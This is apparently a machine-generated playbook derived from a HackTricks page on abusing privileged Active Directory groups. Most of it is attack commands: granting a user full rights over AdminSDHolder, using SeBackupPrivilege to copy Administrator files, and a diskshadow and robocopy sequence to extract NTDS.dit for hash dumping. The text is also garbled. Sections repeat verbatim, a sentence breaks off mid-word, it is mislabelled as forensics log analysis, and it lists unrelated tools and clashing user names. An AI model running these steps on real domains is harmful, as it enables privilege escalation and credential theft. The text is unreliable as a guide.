# Privileged Groups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AF41202A23F82BC2`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/privileged-groups-and-token-privileges.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/privileged-groups-and-token-privileges.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `log_analysis`
**Platform:** Unknown
**Difficulty:** 

## Description

This group can modify DACLs on the domain object, potentially granting DCSync privileges. Techniques for privilege escalation exploiting this group are detailed in Exchange-AD-Privesc GitHub repo.

## Concept

This group can modify DACLs on the domain object, potentially granting DCSync privileges. Techniques for privilege escalation exploiting this group are detailed in Exchange-AD-Privesc GitHub repo.

## Objective

This group can modify DACLs on the domain object, potentially granting DCSync privileges. Techniques for privilege escalation exploiting this group are detailed in Exchange-AD-Privesc GitHub repo.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Account Operators
- AdminSDHolder group
- AD Recycle Bin
- Privilege Escalation

## Tools

file, responder

## Phases

### analysis: Account Operators

This group is empowered to create accounts and groups that are not administrators on the domain. Additionally, it enables local login to the Domain Controller (DC). To identify the members of this group, the following command is executed: Adding new users is permitted, as well as local login to DC01.

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

### analysis: AdminSDHolder group

The AdminSDHolder group's Access Control List (ACL) is crucial as it sets permissions for all "protected groups" within Active Directory, including high-privilege groups. This mechanism ensures the security of these groups by preventing unauthorized modifications. An attacker could exploit this by modifying the AdminSDHolder group's ACL, granting full permissions to a standard user. This would effectively give that user full control over all protected groups. If this user's permissions are alter

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

### analysis: AD Recycle Bin

Membership in this group allows for the reading of deleted Active Directory objects, which can reveal sensitive information:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

### privilege_escalation: Privilege Escalation

Using PsService or sc from Sysinternals, one can inspect and modify service permissions. The Server Operators group, for instance, has full control over certain services, allowing for the execution of arbitrary commands and privilege escalation: This command reveals that Server Operators have full access, enabling the manipulation of services for elevated privileges.

```bash
C:\> .\PsService.exe security AppReadiness
```

**Expected:** reveals that Server Operators have full access, enabling the manipulation of services for elevated privileges.

### analysis: Backup Operators

Membership in the Backup Operators group provides access to the DC01 file system due to the SeBackup and SeRestore privileges. These privileges enable folder traversal, listing, and file copying capabilities, even without explicit permissions, using the FILE_FLAG_BACKUP_SEMANTICS flag. Utilizing specific scripts is necessary for this process. To list group members, execute:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### exploitation: Local Attack

To leverage these privileges locally, the following steps are employed: 1. Import necessary libraries: 2. Enable and verify SeBackupPrivilege: 3. Access and copy files from restricted directories, for instance:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

### exploitation: Local Attack (command 2)

To leverage these privileges locally, the following steps are employed: 1. Import necessary libraries: 2. Enable and verify SeBackupPrivilege: 3. Access and copy files from restricted directories, for instance:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

### exploitation: Local Attack (command 3)

To leverage these privileges locally, the following steps are employed: 1. Import necessary libraries: 2. Enable and verify SeBackupPrivilege: 3. Access and copy files from restricted directories, for instance:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### analysis: Using diskshadow.exe

1. Create a shadow copy of the C drive: 2. Copy NTDS.dit from the shadow copy: Alternatively, use robocopy for file copying: 3. Extract SYSTEM and SAM for hash retrieval: 4. Retrieve all hashes from NTDS.dit:

```bash
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

### analysis: Using diskshadow.exe (command 2)

1. Create a shadow copy of the C drive: 2. Copy NTDS.dit from the shadow copy: Alternatively, use robocopy for file copying: 3. Extract SYSTEM and SAM for hash retrieval: 4. Retrieve all hashes from NTDS.dit:

```bash
Copy-FileSeBackupPrivilege E:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

### analysis: Using diskshadow.exe (command 3)

1. Create a shadow copy of the C drive: 2. Copy NTDS.dit from the shadow copy: Alternatively, use robocopy for file copying: 3. Extract SYSTEM and SAM for hash retrieval: 4. Retrieve all hashes from NTDS.dit:

```bash
robocopy /B F:\Windows\NTDS .\ntds ntds.dit
```

### analysis: DnsAdmins

Members of the DnsAdmins group can exploit their privileges to load an arbitrary DLL with SYSTEM privileges on a DNS server, often hosted on Domain Controllers. This capability allows for significant exploitation potential. To list members of the DnsAdmins group, use:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/privileged-groups-and-token-privileges.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/privileged-groups-and-token-privileges.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
